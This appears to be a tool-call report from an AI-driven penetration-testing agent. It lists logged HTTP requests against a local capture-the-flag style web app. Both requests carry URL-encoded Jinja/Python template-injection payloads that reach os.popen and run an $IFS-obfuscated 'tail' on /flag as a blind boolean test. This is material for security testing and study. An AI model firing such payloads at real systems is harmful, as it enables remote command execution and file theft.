# Tool Call Report: query_http_packet_history

## Basic Info

- **Tool**: query_http_packet_history
- **Call ID**: 3MpZoZXR50ApvcFbQI2woEXF7wu
- **Identifier**: fetch_amortization_request_for

## Parameters

### Parsed Parameters (YAML)

``````````yaml
after_id: 0
before_id: 0
limit: 2
offset: 0
packet_limit: 1500
runtime_id: 326d78c4-b98f-40f4-a763-4dcab48a57e7
url: /amortization
``````````

## Execution Result Preview

``````````
OBSERVATIONS:
total=1517 offset=0 next_offset=2 has_more=true hits=2
http_flow_id=4182 database_id=current method=GET status_code=200 url=http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B31%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3E%271%27%29
source=scan created_at=2026-11-30 22:39:33 updated_at=2026-11-30 22:39:33
--- request (366 bytes) ---
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B31%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3E%271%27%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


--- response (1222 bytes) ---
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 14:39:33 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 986


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
                <tr>
                    <td>1</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
        </tbody>
    </table>
</body>
</html>
    

http_flow_id=4181 database_id=current method=GET status_code=200 url=http://127.0.0.1:32821/amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B31%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3E%270%27%29
source=scan created_at=2026-11-30 22:39:21 updated_at=2026-11-30 22:39:21
--- request (366 bytes) ---
GET /amortization?term=%28%28%29.__class__.__base__.__subclasses__%28%29%5B326%5D.__init__.__globals__%5B%27os%27%5D.popen%28%27tail%24IFS-c%24IFS%2B31%24IFS%2Fflag%27%29.read%28%29%5B0%5D%3E%270%27%29 HTTP/1.1
Host: 127.0.0.1:32821
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


--- response (1222 bytes) ---
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 14:39:21 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 986


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
                <tr>
                    <td>1</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
        </tbody>
    </table>
</body>
</html>
    




ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/258_query_http_packet_history_fetch_amortization_request_for/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/258_query_http_packet_history_fetch_amortization_request_for/result.txt
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/258_query_http_packet_history_fetch_amortization_request_for/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/258_query_http_packet_history_fetch_amortization_request_for/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/258_query_http_packet_history_fetch_amortization_request_for/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/258_query_http_packet_history_fetch_amortization_request_for/result.txt)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/258_query_http_packet_history_fetch_amortization_request_for/manifest.json)
